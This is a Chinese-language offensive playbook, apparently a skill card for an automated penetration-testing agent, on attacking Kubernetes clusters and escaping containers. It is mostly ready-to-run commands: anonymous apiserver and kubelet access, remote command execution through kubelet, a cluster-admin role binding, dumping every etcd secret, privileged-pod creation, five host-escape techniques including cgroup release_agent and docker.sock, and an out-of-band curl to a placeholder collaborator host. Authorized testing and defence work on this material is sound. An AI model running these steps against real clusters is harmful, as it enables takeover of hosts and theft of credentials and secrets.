---
name: k8s-container-escape
description: >-
  K8s 集群面与容器内提权逃逸时用。触发：6443/10250/10255/2379/8080 暴露，`/version` 回 JSON，
  `/api/v1/namespaces` 无 token 回 200，`/pods` 回 Pod 清单，或已拿到 ServiceAccount Token / 已在容器内。
  产出：apiserver 未授权、kubelet 命令执行、etcd 全量 Secrets、容器逃逸到宿主的判据。
group: nonweb
chain_stage: ③ 边界突破·云原生面
absorbed:
  - cloud-k8s / offensive-k8s-attacks / kubelet-anon-pod-surface / k8s-network-recon
  - k8s-container-escape 的 Phase 1 环境识别与攻击决策树
  - 容器逃逸判据（CapEff / hostPath / docker.sock / cgroup release_agent）
version: 1.0.0
---

# K8s 与容器逃逸（apiserver / kubelet / etcd / 逃逸判据）

## 一、触发信号
- 端口面：6443（apiserver）、10250（kubelet TLS）、10255（kubelet 只读）、2379/2380（etcd）、8080（apiserver insecure，老集群）、30000-32767（NodePort）。
- HTTP 面：`/version` 回 `{"major":"1","minor":...}`；`/api/v1/namespaces`、`/api/v1/pods`、`/healthz`、`/metrics` 无凭据可达。
- 容器内信号：`/.dockerenv` 存在、`/run/secrets/kubernetes.io/serviceaccount/token` 可读、`hostname` 形如 `<deploy>-<rs>-<hash>-<rand>`、`env | grep -i kube` 有 `KUBERNETES_SERVICE_HOST`。
- 编排痕迹：`/proc/1/cgroup` 含 `kubepods|docker|containerd|kubepods.slice`。
- 主机侧线索：`kubelet` 默认 10250 只认客户端证书，但很多交付把 `--anonymous-auth=true` 留着。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 跨层成立：容器内能读宿主文件（`/host/etc/shadow`）/ `nsenter` 后 `hostname` 为节点名 / 从 apiserver 起了特权 Pod 并 exec 到宿主 | 三项齐：入口、跨层证据、宿主侧可见结果 |
| `unverified` | 拿到 SA token、kubelet `/pods` 清单、或 etcd 只读到 keys，但没跨层 | 有数据面，无宿主面 |
| `hint` | 只探到端口与 `/version`，或 `can-i` 显示零权限 | 记"K8s 面存在" |
| `false-positive` | 6443 连 `/version` 都 401（强制双向 TLS）、10250 回 404 被当"命令执行可用"、NodePort 上是普通业务端口 | 无一个可用接口即不进成果 |

硬门槛：**「能读 Pod 清单」不是逃逸，能读宿主文件或能起特权 Pod 才是**。报告里必须写清"从哪一层到哪一层"。
## 三、命令
### 3.1 apiserver 未授权（6443 / 8080）
```bash
curl -sk https://<TARGET>:6443/version | head -c 200
curl -sk -o /dev/null -w 'anon pods: %{http_code}\n' https://<TARGET>:6443/api/v1/namespaces/default/pods
curl -sk https://<TARGET>:6443/api/v1/namespaces | head -c 300
curl -sk https://<TARGET>:6443/apis | head -c 200            # 有哪些 API 组
curl -s  -o /dev/null -w 'insecure 8080: %{http_code}\n' http://<TARGET>:8080/api/v1/pods
# 拿到 SA token（多数 Pod 自带）
SA=/var/run/secrets/kubernetes.io/serviceaccount/token
curl -sk -H "Authorization: Bearer $(cat $SA)" https://<TARGET>:6443/api/v1/pods | jq -r '.items[].metadata.name'
# 权限自检（判"能干什么"，别瞎试）
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" auth can-i --list
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" get secrets -A
```
判据：`can-i --list` 出现 `create pods`、`create pods/exec`、`get secrets`、`impersonate` 任一，就是可升级点。`create clusterrolebinding` 直接给当前身份绑 `cluster-admin`：
```bash
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" \
  create clusterrolebinding own --clusterrole=cluster-admin --serviceaccount=default:default
```
### 3.2 kubelet 10250：命令执行（KubeletCs 的 `/run` 与 `/exec`）
```bash
curl -sk https://<TARGET>:10250/pods | head -c 400            # 匿名可读时直接给全部容器清单
curl -sk https://<TARGET>:10250/metrics | head -5
curl -s  http://<TARGET>:10255/pods | head -c 400             # 老版本只读口
# 从 /pods 里挑一个：namespace / pod 名 / container 名
curl -sk https://<TARGET>:10250/pods | jq -r '.items[] | "\(.metadata.namespace) \(.metadata.name) \(.spec.containers[0].name)"'
# 执行（POST，body 里给 cmd；回显通常是纯文本）
curl -sk -X POST "https://<TARGET>:10250/run/<NS>/<POD>/<CONTAINER>" -d 'cmd=id'
curl -sk -X POST "https://<TARGET>:10250/run/<NS>/<POD>/<CONTAINER>" -d 'cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token'
curl -sk -X POST "https://<TARGET>:10250/run/<NS>/<POD>/<CONTAINER>" -d 'cmd=curl -s http://<COLLAB>/k?h=$(hostname)'   # 无回显时的带外确认
# /exec 走 websocket，websocat 更省事
websocat --insecure -H "X-Stream-Protocol-Version: v4.channel.k8s.io" \
  "wss://<TARGET>:10250/exec/<NS>/<POD>/<CONTAINER>?command=sh&command=-c&command=id&stdout=1&stderr=1"
```
判据：`/run` 回体就是命令 stdout（`uid=0(root)` 一类）；`/pods` 回 JSON 且 `.items` 非空。403 只说明匿名被拒，转 §3.1 拿 token 再来。
### 3.3 etcd 2379：全量 Secrets（最值钱的一步）
```bash
export ETCDCTL_API=3
# 无认证 etcd（很多自建集群裸奔）
etcdctl --endpoints=http://<TARGET>:2379 get / --prefix --keys-only | head -40
etcdctl --endpoints=http://<TARGET>:2379 get /registry/secrets --prefix --keys-only | head -40
etcdctl --endpoints=http://<TARGET>:2379 get /registry/secrets/default/<NAME> | strings | head -40
# 有证书时（从 kubelet 或 master 上捡 ca.crt/etcd 证书）
etcdctl --endpoints=https://<TARGET>:2379 --cacert=ca.crt --cert=etcd.crt --key=etcd.key \
  get /registry/secrets --prefix --keys-only
# 快照一把梭（能拍快照就等于把集群数据库拖走）
etcdctl --endpoints=https://<TARGET>:2379 --cacert=ca.crt --cert=etcd.crt --key=etcd.key \
  snapshot save /tmp/etcd.db && ls -lh /tmp/etcd.db
```
判据：keys 列表里出现 `/registry/secrets/`，取出的值 `strings` 后含 `token:`、`ca.crt`、`password` 片段 → Secrets 全量可读。
### 3.4 容器内：先判自己在哪一层，再谈逃逸
```bash
cat /proc/1/cgroup | head -3
ls -la /.dockerenv /run/secrets/kubernetes.io 2>/dev/null
grep -E 'CapEff|CapPrm' /proc/self/status          # 000001ffffffffff = 全 capability（特权容器）
mount | grep -Ei 'hostpath|/host|docker.sock|containerd.sock'
ls -l /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
hostname; cat /etc/hostname
```
逃逸五条路（按命中概率排序，哪条成立走哪条）：
```bash
# ① 特权容器 / CAP_SYS_ADMIN：挂宿主根
mkdir -p /mnt/h && mount /dev/sda1 /mnt/h 2>/dev/null || mount -o bind / /mnt/h
ls /mnt/h/etc/shadow && head -1 /mnt/h/etc/shadow
# ② hostPID=true：直接 nsenter 进宿主 1 号进程
nsenter -t 1 -m -u -i -n -p -- /bin/sh -c 'hostname; id; ls /root'
# ③ 挂了 docker.sock / containerd.sock：起一个挂宿主根的容器
docker -H unix:///var/run/docker.sock run --rm -v /:/host alpine chroot /host sh -c 'id; cat /etc/shadow'
# ④ cgroup v1 release_agent（需 CAP_SYS_ADMIN）
mkdir /tmp/cg && mount -t cgroup -o rdma cgroup /tmp/cg && mkdir /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
echo "/bin/sh -c 'id > /tmp/pwned'" > /tmp/cg/release_agent
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"
# ⑤ 宿主目录可写（hostPath 挂进来的 /etc/kubernetes/manifests）→ 落静态 Pod
ls -ld /etc/kubernetes/manifests /var/lib/kubelet 2>/dev/null
```
判据（这一条决定算不算 `confirmed`）：`/mnt/h/etc/shadow` 首行是宿主 `root:`；或 `nsenter` 后 `hostname` 等于节点名（不是 Pod 名）；或 `docker ps` 能列出本 Pod 之外的容器。任一条成立即跨层，仅"有特权标志"不算。
### 3.5 从 NodePort / Service 网段继续铺
```bash
# 集群内 DNS 与服务发现（Pod 里直接可用）
getent hosts kubernetes.default.svc.cluster.local
for s in $(cat /etc/resolv.conf | awk '/nameserver/{print $2}'); do dig +short -x $s; done
# NodePort 段扫（从容器内或宿主侧都行）
nmap -Pn -p30000-32767 --open -T4 <NODE_IP>
# 有 create pods 权限时起特权 Pod 一步到位
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" run pwn \
  --image=alpine --restart=Never --overrides='{"spec":{"hostPID":true,"hostNetwork":true,
  "containers":[{"name":"pwn","image":"alpine","command":["/bin/sh","-c","sleep 100000"],
  "securityContext":{"privileged":true},"volumeMounts":[{"name":"h","mountPath":"/host"}]}],
  "volumes":[{"name":"h","hostPath":{"path":"/"}}]}}'
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| SA token + `get secrets` | 拖全部 Secrets（含镜像仓库凭据、云 AK/SK） | 本卡 §3.1 → `cloud-iam-privesc` |
| kubelet `/run` 执行 | 在 Pod 语境拿 env，找云元数据 | `cloud-metadata-harvesting` 等价打法、`cloud-iam-privesc` |
| 逃逸到宿主 | 宿主当跳板打控制面与其它节点 | `host-post-exploit`、`tunnel-c2` |
| etcd 快照 | 离线解出全量对象与证书 | 本卡 §3.3 |
| 镜像仓库凭据 | 拉私有镜像找源码与密钥 | `source-leak-git-env` |
| 集群内网段 | 打同网段的数据库与中间件 | `internal-pivot-scan` |
## 五、常见假阴性（这几条最容易判成"打不动"）
1. **6443 只探 `/` 回 404 就收工**：apiserver 的 `/` 恒 404，必须探 `/version`、`/healthz`、`/api/v1/namespaces`。
2. **10250 回 403 判"没洞"**：403 是匿名被拒，但 `/pods` 与 `/run` 的鉴权是分开的；先 `curl -sk https://T:10250/pods`，再换 token 重试，别一次定生死。
3. **`can-i --list` 为空就放弃**：默认 SA 往往只有 `selfsubjectrulesreviews`，但同 Pod 里其它容器、`/var/run/secrets/.../token` 的其它挂载点（如 `/etc/pki/token`）可能有更高权限的 token。
4. **`CapEff` 不是 `1ffffffffff` 就判"非特权"**：`CAP_SYS_ADMIN`（bit 21）单独存在也能挂 cgroup 与宿主盘，看位不看整数值。
5. **`nsenter -t 1` 报 `Operation not permitted` 就判"逃不了"**：那是 `hostPID=false`。转 hostPath / docker.sock / 静态 Pod 三条路，别用一条路否掉全部。
6. **etcd 连上但 `get /` 空**：v3 必须 `--prefix`，且路径前缀是 `/registry/`；没加 prefix 只返回那个精确 key。
## 六、清理与留痕
- 清对象：删掉自己建的 Pod / Deployment / clusterrolebinding（`kubectl delete clusterrolebinding own`），删掉 `/tmp/cg`、`/tmp/pwned`、`/mnt/h` 挂载点。
- 恢复挂载：`umount /mnt/h`、`umount /tmp/cg`，`rmdir` 空目录；确认 `/etc/kubernetes/manifests` 下没有自己写的 yaml。
- 处置 token：本次用过的 SA token 视为已泄露，在报告里点名（`namespace:sa`），便于客户轮转。
- 留痕四件套：入口（端口+接口）、跨层判据（`/host/etc/shadow` 首行或 `nsenter` 后的 `hostname`）、宿主侧可见结果、用到的 token 来源路径。落 `runs/k8s-<host>.md`。
## 七、与相邻卡的分工
本卡负责"从集群外或容器内跨到宿主"这一段，并对 apiserver/kubelet/etcd 三个面给出唯一判据。逃逸到宿主之后的翻文件、找凭据、提权交 `host-post-exploit`；从 Pod 里拿到云元数据或 AK/SK 之后的枚举提权交 `cloud-iam-privesc`；集群内网段铺面交 `internal-pivot-scan`，隧道交 `tunnel-c2`；镜像里的源码与密钥交 `source-leak-git-env`。
